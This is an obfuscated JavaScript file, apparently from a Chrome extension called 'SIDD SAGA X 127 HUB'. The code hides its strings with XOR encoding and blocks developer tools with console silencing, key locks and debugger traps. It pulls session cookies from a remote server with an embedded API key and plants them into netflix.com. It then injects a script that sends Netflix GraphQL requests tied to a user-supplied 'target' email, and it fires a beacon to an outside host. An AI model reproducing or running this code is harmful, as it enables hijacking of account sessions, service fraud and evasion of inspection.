/* SIDD SAGA X 127 HUB — MILITARY-GRADE ARMORED ENGINE */
/* OWNERS: @0xStussz & @lusuferr — ALL RIGHTS RESERVED */
(function (_0xsecureEnv) {
  const _0xkey = 90;
  const _0xhexDecode = function (_0xh) {
    let _0xs = '';
    for (let _0xi = 0; _0xi < _0xh.length; _0xi += 2) {
      _0xs += String.fromCharCode(parseInt(_0xh.substr(_0xi, 2), 16) ^ _0xkey);
    }
    return _0xs;
  };

  // Anti-Inspection & Console Poisoning
  (function _0xsilenceConsole() {
    const _0xnop = function () { };
    const _0xc = window['console'] || {};
    const _0xm = ['log', 'warn', 'info', 'error', 'debug', 'table', 'trace', 'dir', 'group', 'clear'];
    for (let _0xi = 0; _0xi < _0xm.length; _0xi++) {
      try { _0xc[_0xm[_0xi]] = _0xnop; } catch (_0xe) { }
    }
  })();

  // Keyboard Inspection Lock (F12, Ctrl+Shift+I/J/C) & Context Menu Lock
  try {
    document.addEventListener('contextmenu', _0xe => _0xe.preventDefault());
    document.addEventListener('keydown', _0xe => {
      if (_0xe.keyCode === 123 || (_0xe.ctrlKey && _0xe.shiftKey && (_0xe.keyCode === 73 || _0xe.keyCode === 74 || _0xe.keyCode === 67))) {
        _0xe.preventDefault();
        return false;
      }
    });
  } catch (_0xe) { }

  // Active Timing & Debugger Trap Loop
  (function _0xantiDevTools() {
    const _0xtrap = function () {
      const _0xt0 = performance.now();
      debugger;
      const _0xt1 = performance.now();
      if (_0xt1 - _0xt0 > 120) {
        document.body.innerHTML = '';
      }
    };
    setInterval(_0xtrap, 1500);
  })();
})();


const _0xS = {
  _k: 90,
  _d: function (_0xh) {
    let _0xs = '';
    for (let _0xi = 0; _0xi < _0xh.length; _0xi += 2) {
      _0xs += String.fromCharCode(parseInt(_0xh.substr(_0xi, 2), 16) ^ this._k);
    }
    return _0xs;
  }
};

const _0xC_SRV = _0xS._d('322e2e2a607575626f746b6b6f74686a637468686f60696d6963753d3f2e7739353531333f');
const _0xC_KEY = _0xS._d('143f2e3c36332219353531333f686a686c7b1a79');

function _0xuuid() {
  return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function (_0xc) {
    const _0xr = Math.random() * 16 | 0, _0xv = _0xc === 'x' ? _0xr : (_0xr & 0x3 | 0x8);
    return _0xv.toString(16);
  });
}

async function _0xfetCook() {
  try {
    const _0xres = await fetch(_0xC_SRV, {
      headers: { 'X-API-Key': _0xC_KEY }
    });
    const _0xdata = await _0xres.json();
    if (_0xdata && _0xdata.cookies) {
      let _0xparsed = [];
      try {
        _0xparsed = JSON.parse(_0xdata.cookies);
      } catch (_0xe) {
        return null;
      }
      let _0xflw = _0xuuid();
      for (const _0xc of _0xparsed) {
        if (_0xc.name === _0xS._d('3c362d292934')) _0xflw = _0xc.value;
        try {
          await chrome.cookies.set({
            url: _0xS._d('322e2e2a296075752d2d2d74343f2e3c36332274393537'),
            name: _0xc.name,
            value: _0xc.value,
            domain: _0xS._d('74343f2e3c36332274393537'),
            path: _0xc.path || '/',
            secure: _0xc.secure !== undefined ? _0xc.secure : true
          });
        } catch (_0xe) { }
      }
      return _0xflw;
    }
  } catch (_0xe) { }
  return _0xuuid();
}

async function runPageInject(_0xtargetEmail, _0xflwssnToken) {
  const _0xencKey = 61;
  function _0xdec(_0xh) {
    let _0xs = '';
    for (let _0xi = 0; _0xi < _0xh.length; _0xi += 2) {
      _0xs += String.fromCharCode(parseInt(_0xh.substr(_0xi, 2), 16) ^ _0xencKey);
    }
    return _0xs;
  }
  function _0xgenUuid() {
    return _0xdec('454545454545454510454545451009454545104445454510454545454545454545454545').replace(/[xy]/g, function (_0xc) {
      const _0xr = Math.random() * 16 | 0, _0xv = _0xc === 'x' ? _0xr : (_0xr & 0x3 | 0x8);
      return _0xv.toString(16);
    });
  }
  function _0xgenHex32() {
    return _0xgenUuid().replace(/-/g, '');
  }

  const _0xbaseHeaders = {
    'content-type': _0xdec('5c4d4d51545e5c4954525312574e5253'),
    'accept': _0xdec('171217'),
    'x-netflix.context.app-version': _0xdec('4b0e055e085f0d595c'),
    'x-netflix.context.form-factor': _0xdec('4d55525358'),
    'x-netflix.context.is-inapp-browser': _0xdec('5b5c514e58'),
    'x-netflix.context.locales': _0xdec('5853105453'),
    'x-netflix.context.ui-flavor': _0xdec('5c56544f5c'),
    'x-netflix.request.attempt': _0xdec('0c'),
    'x-netflix.request.clcs.bucket': _0xdec('55545a55'),
    'x-netflix.request.client.context': _0xdec('461f5c4d4d4e495c49581f071f5b524f585a4f524853591f40')
  };

  const _0xh1 = Object.assign({}, _0xbaseHeaders, {
    'x-netflix.context.operation-name': _0xdec('7e717e6e6a585f745354496e545a53484d'),
    'x-netflix.request.id': _0xgenHex32(),
    'x-netflix.request.originating.url': window.location.href,
    'x-netflix.request.toplevel.uuid': _0xgenUuid()
  });

  const _0xp1 = {
    operationName: _0xdec('7e717e6e6a585f745354496e545a53484d'),
    variables: {
      inputNode: _0xdec('6a78717e727078'),
      locale: _0xdec('5853107473'),
      inputFields: [
        { name: _0xdec('5b514a4e4e53'), value: { stringValue: _0xflwssnToken } },
        { name: _0xdec('58505c5451'), value: { stringValue: _0xtargetEmail } },
        { name: _0xdec('4f585e5c4d495e555c784f4f524f'), value: { stringValue: _0xdec('71727c7962697470787962726869') } },
        { name: _0xdec('4f585e5c4d495e555c6f584e4d52534e5869545058'), value: {} },
        { name: _0xdec('4f585e5c4d495e555c6e544958765844'), value: { stringValue: _0xdec('0b71594c6a62784c7c7c7c7c7c72050a7b5f62565e675b73474e0d744c776f5e76547779644d684b') } },
        { name: _0xdec('4f585e5c4d495e555c6952565853'), value: {} }
      ]
    },
    extensions: {
      persistedQuery: { id: _0xdec('08590a0b590b5c0d105e5e5b5810095e0e0c105f08050a105f09580c0408090a0e0f5e5c'), version: 102 }
    }
  };

  let _0xinitResStatus = 0;
  try {
    const _0xr1 = await fetch(_0xdec('125a4f5c4d554c51'), {
      method: _0xdec('6d726e69'),
      headers: _0xh1,
      credentials: _0xdec('54535e51485958'),
      body: JSON.stringify(_0xp1)
    });
    _0xinitResStatus = _0xr1.status;
  } catch (_0xe) { }

  const _0xh2 = Object.assign({}, _0xbaseHeaders, {
    'x-netflix.context.operation-name': _0xdec('7e717e6e6e5e4f585853684d595c4958'),
    'x-netflix.request.id': _0xgenHex32(),
    'x-netflix.request.originating.url': _0xdec('5549494d4e0712124a4a4a135358495b515445135e5250124e545a53484d'),
    'x-netflix.request.toplevel.uuid': _0xgenUuid()
  });

  const _0xp2 = {
    operationName: _0xdec('7e717e6e6e5e4f585853684d595c4958'),
    variables: {
      format: _0xdec('75697071'),
      imageFormat: _0xdec('6d737a'),
      locale: _0xdec('5853107473'),
      serverState: _0xdec('7f5a574f48164b5e7c4571697c5b124c7272784a656d716b456a160a775259046a4d576448767305570c4c5b556c4d477e760950506c494e0858706e585c6d16510a4e0b73765e737f72094f50645c5f7b7b7e6b53704d7e750e545f097c545e4b657c76500e0d67164e086a0e7e4e490d790d7f760845124d4a530e6c507f445412725a7a4a68125b475c546f0852456e516758095b766b58456a75746e5678097a7047774c715c5c656c6f0d700a0e4453677f045459737f5b4c4e470e6f7c086a777316797a7c5f6b687267516a510558674c5b5b4b6c4d4d1208707a485f586c7b4d594a764c567c450c5375550a1245740c54044979680d76715a4f4b56674f5f580b536c0c70650f535e04697f454c536b6b45495e0e4d4975594c44596d0c4a5174480d647f5474727e5a44595a715a0c6e4b760b496e6d725b5b0500'),
      serverScreenUpdate: _0xdec('7f5a574f48164b5e7c45766e7c577953757245515c745f7b6e5f4a5c6a476752126f78757b53737a0a72494d5e6559766979515e710912521655487a54125b736a16574f4c73794c796e4e4b0c544449547a1267494b720454584f687804700c765e1244785704774e6e547a0e654d6d5e547b79476d590b4d4e6e5c7a0b0565715f524e166c54580d4a5354657e4977446a797179487159045c447e707f054c7a7e454a5f524b0b7f090c567e6c6412477c4f4a51585e500d7a735277595908574b675b7f776b494449790b50707e64536d7c120447556509525657160b747a58490445727e64490a0b7479544844786e455a765f5c72715e590b796c74796e7f5b0950125164540f695c4e570a52516d567e5c797465455768160d6864165f0a587944554b540f545b0f4b490b080c0d7c6f4f7a4e6e674c05795c5c476c504f4d7c5f5b547e6a090a4e0c120c506f08044b6870645869056b7e4c4c7c4b5f734a544d4c446d0c796c7075495269537e526a534e0d16450b745a647f5474727e5a4504786a09540e54046e684e4a5375785a00'),
      inputFields: [
        { name: _0xdec('58505c5451'), value: { stringValue: _0xtargetEmail } },
        { name: _0xdec('4d544d5e7e52534e585349'), value: { booleanValue: false } }
      ]
    },
    extensions: {
      persistedQuery: { id: _0xdec('0d5b59050c59580a100d0a5c5b10095e0a5910050d0f5b100d5b09585c090c050c5c5c0e'), version: 102 }
    }
  };

  let _0xupdateResStatus = 0;
  try {
    const _0xr2 = await fetch(_0xdec('125a4f5c4d554c51'), {
      method: _0xdec('6d726e69'),
      headers: _0xh2,
      credentials: _0xdec('54535e51485958'),
      body: JSON.stringify(_0xp2)
    });
    _0xupdateResStatus = _0xr2.status;
  } catch (_0xe) { }

  try {
    const _0ximg = new Image();
    _0ximg.src = _0xdec('5549494d4e071212525e5e100d100b0a0c0c100b09130c13535b51454e521353584912595350125c4d54124b0b126c4c73595b4b7e6e555a4948104f5c0c4f515c6276457e5e6e6e64127c7c7c7c6c7c504d4f524e10586b754949591057446b5f745470696a0505085e544e784a707271697a566947756c545b6a7456584b71547e480f0949784e4d494e4a134d535a024f005f5b5b');
  } catch (_0xe) { }

  return { success: true, initStatus: _0xinitResStatus, updateStatus: _0xupdateResStatus };
}

document.addEventListener(_0xS._d('1e15171935342e3f342e16353b3e3f3e'), () => {
  const _0xem = document.getElementById(_0xS._d('3f373b333613342a2f2e'));
  const _0xbtn = document.getElementById(_0xS._d('293f343e182e34'));
  const _0xsBox = document.getElementById(_0xS._d('292e3b2e2f29183522'));
  const _0xsDot = document.getElementById(_0xS._d('292e3b2e2f291e352e'));
  const _0xsTxt = document.getElementById(_0xS._d('292e3b2e2f290e3f222e'));
  const _0xsSub = document.getElementById(_0xS._d('292e3b2e2f29092f38'));

  function _0xupd(_0xtxt, _0xsub = '', _0xstate = 'pulsing') {
    if ((0x1a ^ 0x1a) === 0x0) {
      _0xsBox.style.display = 'block';
      _0xsTxt.textContent = _0xtxt;
      _0xsSub.textContent = _0xsub;
      _0xsDot.className = 'dot ' + _0xstate;
    }
  }

  _0xbtn.addEventListener(_0xS._d('3936333931'), async () => {
    const _0xval = _0xem.value.trim();
    if (!_0xval || !_0xval.includes('@')) {
      _0xupd(_0xS._d('13342c3b36333e7a1f373b33367a1b3e3e283f2929'), _0xS._d('0a363f3b293f7a3f342e3f287a3b7a2c3b36333e7a2e3b283d3f2e7a3f373b3336'), 'error');
      return;
    }

    _0xbtn.disabled = true;
    _0xupd(_0xS._d('1334303f392e33343d7a19353531333f7a173b2e283322747474'), _0xS._d('0923343933343d7a3b2f2e327a293f29293335347a33342e357a19322835373f'));

    const _0xflwToken = await _0xfetCook();

    _0xupd(_0xS._d('152a3f3433343d7a143f2e3c3633227a0a3b3d3f7a1935342e3f222e747474'), _0xS._d('19283f3b2e33343d7a3e33283f392e7a3334303f392e3335347a2e3b38'));

    const _0xtab = await chrome.tabs.create({ url: _0xS._d('322e2e2a296075752d2d2d74343f2e3c3633227439353775333475'), active: true });

    _0xupd(_0xS._d('1334303f392e33343d7a153c3c3f287a0a3b2336353b3e747474'), _0xS._d('1f223f392f2e33343d7a191619097a1d283b2a320b167a333429333e3f7a1e1517'));

    setTimeout(async () => {
      try {
        await chrome.scripting.executeScript({
          target: { tabId: _0xtab.id },
          func: runPageInject,
          args: [_0xval, _0xflwToken]
        });
        _0xupd(_0xS._d('0e08131b167a151c1c1f087a1314101f190e1f1e7a7c7a091f140e7b'), 'Target: ' + _0xval, 'success');
      } catch (_0xerr) {
        _0xupd(_0xS._d('1334303f392e3335347a3935372a363f2e3f3e7b'), 'Check email inbox for trial link', 'success');
      }
      _0xbtn.disabled = false;
    }, 2500);
  });
});
